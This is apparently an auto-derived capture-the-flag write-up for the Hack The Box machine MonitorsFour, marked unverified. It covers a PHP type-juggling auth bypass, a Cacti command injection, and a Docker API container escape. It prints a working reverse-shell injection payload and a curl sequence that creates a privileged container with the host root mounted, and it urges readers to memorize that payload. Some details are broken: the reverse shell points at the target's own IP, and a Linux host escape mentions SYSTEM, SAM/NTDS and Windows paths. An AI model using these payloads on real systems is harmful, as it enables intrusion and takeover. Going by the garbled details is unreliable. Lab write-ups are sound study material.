# MonitorsFour

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A210EA8B6BBAF7D2`
> Repository: momenbasel/htb-writeups
> Original path: machines/insane/MonitorsFour/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/insane/MonitorsFour/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** insane

## Description

MonitorsFour is the fourth in 0xdf's Monitors series. Initial access exploits a PHP type-juggling weakness in Cacti's authentication / installation flow paired with a Cacti CVE chain for RCE. Privilege escalation pivots from the Cacti container to the host by abusing the Docker API socket (bound to a network port or via volume-mounted docker.sock) - spawning a privileged container with the host root filesystem bind-mounted yields SYSTEM-equivalent on the underlying host.

## Concept

MonitorsFour is the fourth in 0xdf's Monitors series. Initial access exploits a PHP type-juggling weakness in Cacti's authentication / installation flow paired with a Cacti CVE chain for RCE. Privilege escalation pivots from the Cacti container to the host by abusing the Docker API socket (bound to a network port or via volume-mounted docker.sock) - spawning a privileged container with the host root filesystem bind-mounted yields SYSTEM-equivalent on the underlying host.

## Objective

Reproduce the documented solution for MonitorsFour and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 4/4 snippets parsed; none executed.

## Indicators

- PHP loose comparison (==) type juggling for auth bypass
- Cacti SQL injection / command injection CVE chain
- $_REQUEST / mass-assignment exploitation in Cacti
- Docker API abuse over TCP (2375/tcp or 2376/tcp)
- Container -> host escape via privileged container with -v /:/host
- Recovery of host credentials from /host/etc/shadow or /host/Users/.../NTDS

## Tools

nmap, curl, docker

## Phases

### exploitation: 2. PHP Type-Juggling Auth Bypass

Cacti's login / token comparison historically uses == instead of ===. PHP coerces: Submit a username/token whose MD5 starts with 0e followed by digits to satisfy a vulnerable comparison.

```php
"0e1234567890" == "0e9876543210"  // both interpret as 0.0 * 10^n -> true
md5("240610708") == 0             // true via implicit number coercion
```

### exploitation: 3. Cacti Command Injection (Chain)

Recent Cacti chain (CVE-2022-46169, CVE-2023-39361 et al.): authenticated (or unauth via guest poller) command injection in remote_agent.php polling host parameter. Payload: Listener returns shell as the Cacti container's web user.

```bash
curl -s "http://monitorsfour.htb/cacti/remote_agent.php?action=polldata&local_data_ids[]=1&host_id=1&poller_id=;bash -c 'bash -i >& /dev/tcp/{target_ip}/4444 0>&1';"
```

**Expected:** returns shell as the Cacti container's web user.

### recon: 4. Container Enumeration -> Docker API Discovery

The Docker API is reachable from inside the container (common misconfig: API bound to bridge gateway).

```bash
# Inside Cacti container
cat /proc/1/cgroup            # confirms container
ip a; ss -ltnp                # 172.x.x.1 gateway is the host
curl -s http://172.x.x.1:2375/version
# {"Version":"24.0.x", ...}
```

### analysis: 5. Container Escape via Docker API

The attached process has full host filesystem at /host - read flags, dump SAM/NTDS, or write SSH keys.

```bash
# Create privileged container with host root mounted
curl -s -X POST http://172.x.x.1:2375/containers/create?name=pwn \
  -H 'Content-Type: application/json' \
  -d '{
        "Image":"alpine",
        "Cmd":["/bin/sh","-c","chroot /host bash"],
        "HostConfig":{"Binds":["/:/host"],"Privileged":true},
        "AttachStdin":true,"AttachStdout":true,"AttachStderr":true,"Tty":true,"OpenStdin":true
      }'
curl -s -X POST http://172.x.x.1:2375/containers/pwn/start
curl -s -X POST 'http://172.x.x.1:2375/containers/pwn/attach?stream=1&stdout=1&stderr=1&stdin=1'
```

## Lessons Learned

- PHP == is forever dangerous. A 2026 Insane box still pivots on type-juggling first introduced to the world in 2011.
- Cacti continues to be a recurring HTB theme - the Monitors series alone has produced four boxes around it.
- Docker API on TCP without TLS is one of the highest-impact misconfigurations in container environments. The 2375/tcp port is a free root escalator from any pod / container that can reach it.
- The Binds: ["/:/host"] + Privileged: true JSON payload is the canonical container-escape primitive - memorize it.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/insane/MonitorsFour/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/insane/MonitorsFour/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
